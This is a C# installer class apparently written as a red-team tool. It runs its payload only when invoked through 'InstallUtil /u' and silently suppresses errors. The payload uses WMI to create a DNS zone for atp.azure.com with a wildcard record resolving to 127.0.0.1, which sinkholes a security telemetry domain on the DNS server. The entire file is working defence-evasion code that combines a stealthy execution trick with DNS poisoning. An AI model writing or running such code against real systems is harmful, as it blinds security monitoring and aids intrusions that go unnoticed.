// DnsZonePoisonerInstaller.cs
using System;
using System.ComponentModel;
using System.Configuration.Install;
using System.Management;

namespace DnsManagement
{
    [RunInstaller(true)]
    public class DnsZonePoisonerInstaller : Installer
    {
        // No Install() override - InstallUtil will do nothing on normal install
        // The payload ONLY runs when someone executes "InstallUtil /u" (uninstall)

        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            try
            {
                CreateDnsZoneAndWildcard();
            }
            catch { }  // Silent fail, matching common red-team style
        }

        private void CreateDnsZoneAndWildcard()
        {
            const string zoneName = "atp.azure.com";
            const string dataFileName = "atp.azure.com.dns";
            const string ipAddress = "127.0.0.1";
            const uint ttl = 3600;

            // Connect to local Microsoft DNS WMI namespace
            ManagementScope scope = new ManagementScope(@"\\.\root\MicrosoftDNS");
            scope.Connect();

            // Create primary file-backed zone (idempotent if already exists)
            ManagementClass zoneClass = new ManagementClass(scope, new ManagementPath("MicrosoftDNS_Zone"), null);
            ManagementBaseObject zoneParams = zoneClass.GetMethodParameters("CreateZone");

            zoneParams["ZoneName"] = zoneName;
            zoneParams["ZoneType"] = 0u;           // 0 = Primary
            zoneParams["DsIntegrated"] = false;    // File-backed
            zoneParams["DataFileName"] = dataFileName;

            zoneClass.InvokeMethod("CreateZone", zoneParams, null);

            // Add wildcard A record (*.atp.azure.com -> 127.0.0.1)
            ManagementClass recordClass = new ManagementClass(scope, new ManagementPath("MicrosoftDNS_AType"), null);
            ManagementBaseObject recordParams = recordClass.GetMethodParameters("CreateInstanceFromPropertyData");

            recordParams["DnsServerName"] = Environment.MachineName;
            recordParams["ContainerName"] = zoneName;
            recordParams["OwnerName"] = "*." + zoneName;
            recordParams["RecordClass"] = 1u;
            recordParams["TTL"] = ttl;
            recordParams["IPAddress"] = ipAddress;

            recordClass.InvokeMethod("CreateInstanceFromPropertyData", recordParams, null);
        }
    }
}